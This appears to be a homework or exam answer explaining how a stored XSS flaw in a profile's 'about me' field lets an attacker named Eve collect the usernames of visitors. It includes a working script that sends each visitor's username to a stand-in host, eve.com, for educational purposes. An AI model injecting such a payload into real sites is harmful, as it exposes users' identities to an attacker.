# Answer to Question A: Privacy Violation

Eve can exploit the Cross-Site Scripting (XSS) vulnerability in the "about me" section of her profile to discover the usernames of users visiting her profile. Here's how:

1. **Injecting Malicious Script**:
   - Eve includes a script in the "about me" section that runs when a user visits her profile.
   - This script extracts the username displayed in the corner of the page.

2. **Sending Data to Eve's Server**:
   - The script sends the extracted username to a server controlled by Eve using an HTTP request.
   - Example script:
     ```html
     <script>
       function sendUsername(username) {
         var xhr = new XMLHttpRequest();
         xhr.open("GET", "http://eve.com/collect?username=" + encodeURIComponent(username), true);
         xhr.send();
       }
       var usernameElement = document.querySelector('.username');
       if (usernameElement) {
         var username = usernameElement.textContent;
         sendUsername(username);
       }
     </script>
     ```

3. **Collecting Usernames**:
   - Eve's server collects the usernames sent by the script.
   - By analyzing this data, Eve can discover the usernames of users visiting her profile.

This method allows Eve to violate the privacy of users by uncovering their usernames.